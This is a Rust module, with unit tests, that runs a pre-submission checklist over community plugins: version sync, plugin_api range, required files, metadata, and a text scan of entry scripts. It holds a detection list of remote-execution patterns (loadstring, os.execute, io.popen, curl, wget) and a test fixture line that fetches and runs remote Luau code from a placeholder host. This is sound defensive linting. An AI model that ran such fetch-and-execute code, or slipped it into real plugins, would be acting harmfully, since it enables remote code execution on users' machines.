//! Plugin release checklist (Milestone H4).
//!
//! The community plugin ecosystem (git sources with a `catalog.toml`
//! index; each plugin a directory with `plugin.toml`, Luau entries,
//! `README.md`, `thumbnail.webp`, `translations/en.json`) has review
//! rules that are exactly the kind of mistake a tool should catch
//! before submission: version drift between `plugin.toml` and
//! `catalog.toml`, missing thumbnail/README/translations, undeclared
//! dependencies, obfuscated or remotely-fetched code.
//!
//! This module turns those rules into a checklist over data the
//! caller supplies (manifest + file texts). It reads no filesystem,
//! executes nothing and installs nothing; unknown facts are reported
//! as `unknown`, never guessed. Facts about the ecosystem shape come
//! from the owner's 74-project analysis (2026-12-23) and the verified
//! manifest docs in `docs/adapters/noctalia-plugin-verification.md`.

use std::collections::BTreeMap;

use scarlix_core::PluginManifest;
use serde::{Deserialize, Serialize};

use crate::plugin_api::{parse_plugin_api, MAX_SUPPORTED_PLUGIN_API, MIN_SUPPORTED_PLUGIN_API};
use crate::plugin_scaffold::noctalia_plugin_id;

/// Everything the checklist needs, supplied by the caller so the
/// check itself stays pure and testable.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ReleaseChecklistInput {
    /// `plugin.toml` text, when the plugin directory has one.
    #[serde(default)]
    pub plugin_toml: Option<String>,
    /// Source `catalog.toml` text, when releasing into a source.
    #[serde(default)]
    pub catalog_toml: Option<String>,
    /// Relative paths present in the plugin directory.
    #[serde(default)]
    pub files: Vec<String>,
    /// Text contents of entry scripts, keyed by relative path, for
    /// the no-obfuscated/no-remote-code review checks. Code is
    /// inspected as text only — never executed.
    #[serde(default)]
    pub entry_texts: BTreeMap<String, String>,
}

/// One checklist line. `status` is `pass`, `warn`, `fail` or
/// `unknown` (the fact could not be determined from the input).
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ChecklistItem {
    pub id: String,
    pub label: String,
    pub status: String,
    pub detail: String,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ReleaseChecklist {
    pub plugin_id: String,
    pub version: String,
    /// True when no item failed. Warnings/unknowns still need a
    /// human look before submission.
    pub ready: bool,
    pub items: Vec<ChecklistItem>,
}

fn item(id: &str, label: &str, status: &str, detail: impl Into<String>) -> ChecklistItem {
    ChecklistItem {
        id: id.to_string(),
        label: label.to_string(),
        status: status.to_string(),
        detail: detail.into(),
    }
}

/// Root-level string key from TOML text (`key = "value"` before the
/// first table header). Deliberately tiny: the checklist reads the
/// few scalar fields it checks, it is not a TOML parser.
fn toml_root_string(text: &str, key: &str) -> Option<String> {
    for line in text.lines() {
        let line = line.trim();
        if line.starts_with('[') {
            break;
        }
        if let Some(rest) = line.strip_prefix(key) {
            let rest = rest.trim_start();
            if let Some(value) = rest.strip_prefix('=') {
                let value = value.trim();
                if let Some(inner) = value.strip_prefix('"').and_then(|v| v.strip_suffix('"')) {
                    return Some(inner.to_string());
                }
                return None;
            }
        }
    }
    None
}

/// Version recorded for `plugin_id` in a catalog index: the first
/// `version = "..."` after the line naming the plugin id. `None`
/// when the catalog does not mention the plugin — reported as
/// unknown, not as drift.
fn catalog_version(catalog: &str, plugin_id: &str) -> Option<String> {
    let mut seen_plugin = false;
    for line in catalog.lines() {
        let line = line.trim();
        if line.contains(plugin_id) {
            seen_plugin = true;
            continue;
        }
        if seen_plugin {
            if let Some(rest) = line.strip_prefix("version") {
                let rest = rest.trim_start();
                if let Some(value) = rest.strip_prefix('=') {
                    let value = value.trim();
                    if let Some(inner) = value.strip_prefix('"').and_then(|v| v.strip_suffix('"')) {
                        return Some(inner.to_string());
                    }
                }
            }
            // Next catalog entry starts: stop, the version we want
            // belongs to this plugin's block.
            if line.starts_with("[[") {
                break;
            }
        }
    }
    None
}

const REMOTE_CODE_PATTERNS: &[&str] = &[
    "http://",
    "https://",
    "loadstring",
    "os.execute",
    "io.popen",
    "curl ",
    "wget ",
];

/// Run the release checklist for one plugin.
pub fn release_checklist(
    plugin: &PluginManifest,
    input: &ReleaseChecklistInput,
) -> ReleaseChecklist {
    let plugin_id = noctalia_plugin_id(plugin);
    let mut items = Vec::new();

    // Universal manifest validity (core rules).
    let manifest_errors = plugin.validate();
    items.push(if manifest_errors.is_empty() {
        item(
            "manifest.valid",
            "Universal plugin manifest is valid",
            "pass",
            "SUDP plugin manifest passes core validation.",
        )
    } else {
        item(
            "manifest.valid",
            "Universal plugin manifest is valid",
            "fail",
            manifest_errors
                .iter()
                .map(|e| format!("{}: {}", e.path, e.message))
                .collect::<Vec<_>>()
                .join("; "),
        )
    });

    // plugin.toml presence + version sync + plugin_api range.
    match &input.plugin_toml {
        None => items.push(item(
            "plugin-toml.present",
            "plugin.toml exists",
            "unknown",
            "No plugin.toml text supplied; export the scaffold first.",
        )),
        Some(toml) => {
            items.push(item(
                "plugin-toml.present",
                "plugin.toml exists",
                "pass",
                "plugin.toml supplied for checking.",
            ));
            match toml_root_string(toml, "version") {
                Some(v) if v == plugin.version => items.push(item(
                    "version.plugin-toml",
                    "plugin.toml version matches the manifest",
                    "pass",
                    format!("Both declare {}.", plugin.version),
                )),
                Some(v) => items.push(item(
                    "version.plugin-toml",
                    "plugin.toml version matches the manifest",
                    "fail",
                    format!(
                        "plugin.toml declares {v}, manifest declares {} — sync them before release.",
                        plugin.version
                    ),
                )),
                None => items.push(item(
                    "version.plugin-toml",
                    "plugin.toml version matches the manifest",
                    "fail",
                    "plugin.toml has no root version; Noctalia rejects manifests without one.",
                )),
            }
            match parse_plugin_api(toml) {
                Some(api)
                    if (MIN_SUPPORTED_PLUGIN_API..=MAX_SUPPORTED_PLUGIN_API).contains(&api) =>
                {
                    items.push(item(
                        "plugin-api.range",
                        "plugin_api inside the verified range",
                        "pass",
                        format!(
                            "plugin_api = {api} (verified range {MIN_SUPPORTED_PLUGIN_API}..={MAX_SUPPORTED_PLUGIN_API} on the tested shell)."
                        ),
                    ))
                }
                Some(api) => items.push(item(
                    "plugin-api.range",
                    "plugin_api inside the verified range",
                    "fail",
                    format!(
                        "plugin_api = {api} is outside {MIN_SUPPORTED_PLUGIN_API}..={MAX_SUPPORTED_PLUGIN_API}; lint does not enforce this, the enable gate does."
                    ),
                )),
                None => items.push(item(
                    "plugin-api.range",
                    "plugin_api inside the verified range",
                    "fail",
                    "plugin.toml declares no plugin_api; it is mandatory.",
                )),
            }
            // Declared dependencies: metadata only upstream, but the
            // review rules want them declared, not discovered.
            if toml
                .lines()
                .any(|l| l.trim_start().starts_with("dependencies"))
            {
                items.push(item(
                    "dependencies.declared",
                    "Dependencies are declared",
                    "pass",
                    "plugin.toml declares dependencies (metadata only upstream).",
                ));
            } else {
                items.push(item(
                    "dependencies.declared",
                    "Dependencies are declared",
                    "warn",
                    "No dependencies key in plugin.toml. Declare them explicitly (an empty list is a statement too) so reviewers do not have to discover them.",
                ));
            }
        }
    }

    // catalog.toml version sync (the classic drift mistake).
    match &input.catalog_toml {
        None => items.push(item(
            "version.catalog",
            "catalog.toml version is in sync",
            "unknown",
            "No catalog.toml supplied (only needed when releasing into a plugin source).",
        )),
        Some(catalog) => match catalog_version(catalog, &plugin_id) {
            Some(v) if v == plugin.version => items.push(item(
                "version.catalog",
                "catalog.toml version is in sync",
                "pass",
                format!("Catalog and manifest both declare {}.", plugin.version),
            )),
            Some(v) => items.push(item(
                "version.catalog",
                "catalog.toml version is in sync",
                "fail",
                format!(
                    "catalog.toml records {v} for {plugin_id}, manifest declares {} — update the catalog entry (and its updated_at) in the same release.",
                    plugin.version
                ),
            )),
            None => items.push(item(
                "version.catalog",
                "catalog.toml version is in sync",
                "unknown",
                format!("{plugin_id} not found in the supplied catalog.toml."),
            )),
        },
    }

    // Directory contents: README, thumbnail, translations.
    let has = |name: &str| {
        input
            .files
            .iter()
            .any(|f| f == name || f.ends_with(&format!("/{name}")))
    };
    items.push(if has("README.md") {
        item(
            "files.readme",
            "README.md present",
            "pass",
            "README.md found.",
        )
    } else {
        item(
            "files.readme",
            "README.md present",
            "warn",
            "Community sources expect a README.md in the plugin directory.",
        )
    });
    items.push(if has("thumbnail.webp") {
        item(
            "files.thumbnail",
            "thumbnail.webp present",
            "pass",
            "thumbnail.webp found (960x540 expected by the catalog; dimensions not verified here).",
        )
    } else {
        item(
            "files.thumbnail",
            "thumbnail.webp present",
            "warn",
            "No thumbnail.webp; catalog cards expect one (960x540).",
        )
    });
    items.push(if has("translations/en.json") {
        item(
            "files.translations",
            "translations/en.json present",
            "pass",
            "Setting label keys resolve against translations/en.json.",
        )
    } else {
        item(
            "files.translations",
            "translations/en.json present",
            "warn",
            "No translations/en.json; label_key settings would fail lint.",
        )
    });

    // Metadata reviewers look for.
    items.push(if plugin.license.is_some() {
        item(
            "metadata.license",
            "License declared",
            "pass",
            format!("License: {}.", plugin.license.as_deref().unwrap_or("")),
        )
    } else {
        item(
            "metadata.license",
            "License declared",
            "warn",
            "No license in the manifest (upstream defaults to MIT — declare it explicitly instead of relying on the default).",
        )
    });
    items.push(if plugin.description.is_some() {
        item(
            "metadata.description",
            "Description present",
            "pass",
            "Catalog card has a description.",
        )
    } else {
        item(
            "metadata.description",
            "Description present",
            "warn",
            "No description; the catalog card would be blank.",
        )
    });

    // Review rules over entry code, as text only.
    if input.entry_texts.is_empty() {
        items.push(item(
            "code.review",
            "No obfuscated or remotely-fetched code",
            "unknown",
            "No entry script text supplied to inspect.",
        ));
    } else {
        let mut hits: Vec<String> = Vec::new();
        for (path, text) in &input.entry_texts {
            for pattern in REMOTE_CODE_PATTERNS {
                if text.contains(pattern) {
                    hits.push(format!("{path} contains {pattern:?}"));
                }
            }
            // A very long single line is the usual obfuscation smell.
            if text.lines().any(|l| l.len() > 500) {
                hits.push(format!(
                    "{path} has a line over 500 characters (possible obfuscation)"
                ));
            }
        }
        items.push(if hits.is_empty() {
            item(
                "code.review",
                "No obfuscated or remotely-fetched code",
                "pass",
                "No remote-fetch/exec patterns or obfuscation smells in the supplied entries. This is a text check, not a security audit.",
            )
        } else {
            item(
                "code.review",
                "No obfuscated or remotely-fetched code",
                "warn",
                format!(
                    "Review before submission: {}. Community rules reject downloading and running remote code.",
                    hits.join("; ")
                ),
            )
        });
    }

    let ready = !items.iter().any(|i| i.status == "fail");
    ReleaseChecklist {
        plugin_id,
        version: plugin.version.clone(),
        ready,
        items,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn plugin() -> PluginManifest {
        PluginManifest::from_json(include_str!(
            "../../../examples/plugins/example-plugin/plugin.json"
        ))
        .unwrap()
    }

    fn good_input() -> ReleaseChecklistInput {
        ReleaseChecklistInput {
            plugin_toml: Some(
                "id = \"example-author/example-plugin\"\nname = \"Example Plugin\"\nversion = \"1.0.0\"\nplugin_api = 3\ndependencies = []\n"
                    .into(),
            ),
            catalog_toml: Some(
                "[[plugin]]\nid = \"example-author/example-plugin\"\nversion = \"1.0.0\"\n".into(),
            ),
            files: vec![
                "plugin.toml".into(),
                "README.md".into(),
                "thumbnail.webp".into(),
                "translations/en.json".into(),
                "widget.luau".into(),
            ],
            entry_texts: BTreeMap::from([(
                "widget.luau".to_string(),
                "function update() end\n".to_string(),
            )]),
        }
    }

    #[test]
    fn clean_release_is_ready() {
        let report = release_checklist(&plugin(), &good_input());
        assert!(report.ready, "{:?}", report.items);
        assert!(report.items.iter().all(|i| i.status == "pass"));
    }

    #[test]
    fn version_drift_fails() {
        let mut input = good_input();
        input.plugin_toml = Some("version = \"0.9.0\"\nplugin_api = 3\n".into());
        input.catalog_toml = Some(
            "[[plugin]]\nid = \"example-author/example-plugin\"\nversion = \"0.8.0\"\n".into(),
        );
        let report = release_checklist(&plugin(), &input);
        assert!(!report.ready);
        for id in ["version.plugin-toml", "version.catalog"] {
            assert!(
                report
                    .items
                    .iter()
                    .any(|i| i.id == id && i.status == "fail"),
                "{id}"
            );
        }
    }

    #[test]
    fn missing_pieces_warn_or_unknown_not_pass() {
        let report = release_checklist(&plugin(), &ReleaseChecklistInput::default());
        assert!(report.ready, "unknowns/warns do not fail readiness");
        for id in [
            "plugin-toml.present",
            "version.catalog",
            "files.thumbnail",
            "code.review",
        ] {
            let found = report.items.iter().find(|i| i.id == id).unwrap();
            assert_ne!(found.status, "pass", "{id}");
        }
    }

    #[test]
    fn remote_code_patterns_flagged() {
        let mut input = good_input();
        input.entry_texts.insert(
            "widget.luau".into(),
            "local x = loadstring(game:HttpGet(\"https://example.invalid/x\"))()\n".into(),
        );
        let report = release_checklist(&plugin(), &input);
        let review = report.items.iter().find(|i| i.id == "code.review").unwrap();
        assert_eq!(review.status, "warn");
        assert!(review.detail.contains("loadstring"));
    }

    #[test]
    fn api_out_of_range_fails() {
        let mut input = good_input();
        input.plugin_toml = Some("version = \"1.0.0\"\nplugin_api = 999\n".into());
        let report = release_checklist(&plugin(), &input);
        assert!(!report.ready);
        assert!(report
            .items
            .iter()
            .any(|i| i.id == "plugin-api.range" && i.status == "fail"));
    }
}
